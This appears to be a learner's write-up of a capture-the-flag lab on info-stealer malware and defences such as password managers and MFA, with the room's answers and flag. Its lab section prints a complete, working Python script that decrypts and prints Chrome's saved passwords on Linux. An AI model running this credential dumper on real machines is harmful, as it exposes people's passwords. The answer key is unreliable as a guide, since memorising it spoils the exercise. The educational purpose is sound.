# The Pickpocket
## Introduction 
On one recovered machine, she finds something small and unremarkable: a tiny program that had been sitting quietly in the background, doing nothing you could see or hear. But it wasn't doing nothing. It had been lifting the saved passwords out of people's web browsers, one machine at a time, all across town. That is how the Bandits managed to stroll into every computer in Wareville as if they owned it.

This is about awareness. By the end, you'll know what this kind of thing does, why it works, and the handful of simple habits that stop it cold.

Learning Objectives
- Understand what malware is, and the myths that let it succeed
- Recognize the main types of malware and how they differ
- See how an info stealer lifts the passwords saved in your web browser
- Learn the everyday habits that stop it: a password manager, MFA, and careful downloads
- Watch a safe stand-in info stealer at work, and see a password manager shut it down
## What is Malware? 
Malware - malicious software, a program written to do something harmful to you, your computer, or your information, typically under the radar
### A Few Myths Worth Clearing Up
Common ideas which are simply not true:
- "I'd know if my computer was infected" Most successful maleware is designed to stay hidden and avoid raising your suspicion 
- "It only happens if you visit dodgy websites" everyday ordinary trustworthy-looking downloads, email attachments and even ads can carry malware
- "Antivirus means I'm completely safe" antivirus is a helpful tool but not impenetrable, having healthy habits matter just as much
- "It's only a problem for big companies" everyday people are targeted often precisely because their accounts are valuable and often less protected

| Type | In plain English | Everyday analogy | 
|---|---|---|
| Virus | Hides inside a file or program and spreads when you run it | A cold that spreads when people share things |
| Worm | Spreads by itself across a network, no clicking needed | A week that spreads on its own |
| Trojan | Pretends to be something safe so you'll open it | A gift box with something nasty inside |
| Ransomware | Locks you files and demands payment to unlock them | A burglar who charges your locks and charges you for the key |
| Spyware/ Info stealer | Quietly watches and steals your data | A pickpocketing going through your pockets unnoticed |
| Adware | Buries you in ads and tracks what you do | Junk mail that never stops |

### Section Questions: 
What two words is "malware" short for? **Malicious Software**

Which type of malware pretends to be something safe so that you'll open it? **Trojan**

Which type of malware quietly watches and steals your data? (One word) **spyware**

## There's No Such Thing as Free Software
McSkidy is dealing with spyware. The question: How did it get on everyone's machines and how do we make sure it can't hurt us again?

### How a Pickpocket Gets Into Your Pocket
The software needs someone to run it, here are the most common tricks: 
- "Free" versions of software that normally cost money. 
- Fake downloads
- Ads and search results that aren't what they claim.
- Email attachments and links

Info Stealer step by step: 
1) You download it
2) It runs on your PC
3) It raids your browser
4) It reaches the attacker
5) They log in as you

If something valuable is being handed to you for free, stop and ask why. Making good software costs real money. When the price tag disappears, the cost usually hasn't. It's just been moved somewhere you can't see. Very often, you and your data are the payment.

### Why Your Browser's Saved Passwords Are a Jackpot
A single spot where you ask your browser to save your passwords is not as secure as you'd imagine. They sit in an encrypted state but the key to decrypt them is on the same machine (your computer). So when a program runs as you, it can simply ask for that key the same way your browser does and have your passwords.

### The Habits That Shut It Down
To shut this down, you need three habits: 
1) Use a password manager instead of your browser. -  A password manager is a separate app whose only job is to store your passwords in a proper locked vault. The vault stays locked behind one strong master password that you type and that isn't just sitting unlocked on the machine. If a stealer grabs the vault file, it gets a locked box with no key, very different from the browser's "here you go" behavior.
2) Turn on the second step (MFA/Two-step verification) - A note of honesty for the curious: clever stealers sometimes grab your logged-in "session" too, which can occasionally bypass the second step. That's not a reason to skip MFA, which is still a huge improvement. It's a reason to combine all three habits rather than relying on any one alone.
3) Be careful what you download

### Section Questions: 
According to this task, what should you use instead of your browser to store your passwords? (Two words) **Password Manager**

What is the name of the security habit, often called "two-step verification," that requires a second thing besides your password to log in? (Two words, or its three-letter abbreviation) **Multi-Factor Authentication**

The info stealer can read your scrambled browser passwords because the key that unlocks them is kept on the same [ ? ] as the passwords. (One word) **Computer**

Is a cracked copy of expensive software a safe way to save money? (Yea/Nay) **Nay**

## Catch It in the Act
Opening our machine we have a folder titled recovered-tools which includes two files, `peek-passwords.sh` and `peek-passwords.py`. 

The contents of `peek-passwords.sh`: 
```
#!/bin/bash
DIR="$(cd "$(dirname "$0")" && pwd)"
if [ "$1" = "--target" ] && [ "$2" = "vault" ]; then
  VAULT="$HOME/vault/vanfreezy.kdbx"
  echo "[*] Trying to steal from the password-manager vault: $VAULT"
  if echo "" | keepassxc-cli ls "$VAULT" >/dev/null 2>&1; then
    echo "[+] Vault opened (should not happen in the lab)."
  else
    echo "[!] The vault is LOCKED."
    echo "[!] It needs a master password that is NOT stored on this machine."
    echo "[!] Nothing was stolen."
  fi
  exit 0
fi
python3 "$DIR/peek-passwords.py"
```
The contents of `peek-passwords.py`:
```pytthon
#!/usr/bin/env python3
# peek-passwords.py - reads Chrome's saved logins on THIS machine and prints them.
# The real technique a Linux info-stealer uses: AES-decrypt the saved passwords.
import sqlite3, shutil, os, glob, tempfile
try:
    from Crypto.Cipher import AES
    from Crypto.Protocol.KDF import PBKDF2
    from Crypto.Hash import SHA1
except ModuleNotFoundError:          # Debian/Ubuntu ship pycryptodome as Cryptodome
    from Cryptodome.Cipher import AES
    from Cryptodome.Protocol.KDF import PBKDF2
    from Cryptodome.Hash import SHA1

DB  = os.path.expanduser("~/.config/google-chrome/Default/Login Data")
KEY = PBKDF2(b"peanuts", b"saltysalt", dkLen=16, count=1, hmac_hash_module=SHA1)

def decrypt(blob):
    if not blob:
        return ""
    if blob[:3] in (b"v10", b"v11"):
        blob = blob[3:]
    try:
        dec = AES.new(KEY, AES.MODE_CBC, b" " * 16).decrypt(blob)
        return dec[:-dec[-1]].decode("utf-8", "replace")
    except Exception:
        return "<could not decrypt>"

if not os.path.exists(DB):
    print("[!] No Chrome password database found."); raise SystemExit

tmp = tempfile.mkdtemp()
for f in glob.glob(DB + "*"):        # copy so a running Chrome can't lock us out
    shutil.copy2(f, os.path.join(tmp, os.path.basename(f)))
con  = sqlite3.connect(os.path.join(tmp, "Login Data"))
rows = con.execute("SELECT origin_url, username_value, password_value FROM logins").fetchall()
con.close()

print(f"\n[*] Found {len(rows)} saved login(s) in this browser:\n")
for url, user, pw in rows:
    print(f"  [+] {url}")
    print(f"      username: {user}")
    print(f"      password: {decrypt(pw)}\n")

```
You only need to run the first one. This is our safe stand-in for the info stealer. Do exactly what the real one did, read the browser's saved passwords, and watch what comes out:

The tool has outputs every login the residents saved in their browsers and printed the usernames and passwords in plain text. No locked vault, no master password, nothing standing in its way. This is the whole attack. It really is this quick and this quiet.

If we aim it at the vault the tool is unable to steal from the password manager.

### What You Just Learned
You've now seen, first-hand, why McSkidy was so worried, and why the fix is so reachable:

- Malware is simply software built to work against you, and the sneakiest kind is the sort you never notice.
- An info stealer quietly lifts your data, especially the passwords saved in your browser, which it can unscramble in seconds because the key is right there on the machine.
- It usually arrives disguised as something you wanted, often "free" software, so be careful what you download.
- The residents who used a password manager, switched on MFA, and downloaded carefully were the ones the Bandits couldn't rob.
- Thanks to you, Wareville knows how the lights went out, and how to make sure the Bandits leave empty-handed next time.


### Section Questions: 
What is the flag hidden among the stolen logins? **THM{y0ur_br0ws3r_sp1lls_secr3ts}**

Correct Answer
When you pointed the tool at the password manager vault, what did it manage to steal? (One word) **Nothing**

## Debrief
Win
You executed the stand-in info stealer, which dumped browser-saved passwords and surfaced the flag, demonstrating how credential theft works.

Seeing browser-saved credentials exposed firsthand makes the risk of info stealers concrete.

Flow:
- Run ./peek-passwords.sh from the tool directory
- Review plaintext credentials in output
- Identify flag in stolen logins
You pointed the tool at the vault and confirmed no credentials were returned, validating that a master-password-protected vault resists the same attack path.

Contrasting the two targets shows why password managers are an effective defense against info stealers.

Flow:
- Run tool with --target vault
- Check last output line for result
- Compare with browser store outcome


Action points
• Check tool output for lines that report results
  Read the final line of each run to confirm what was stolen or blocked, rather than assuming an empty result means failure.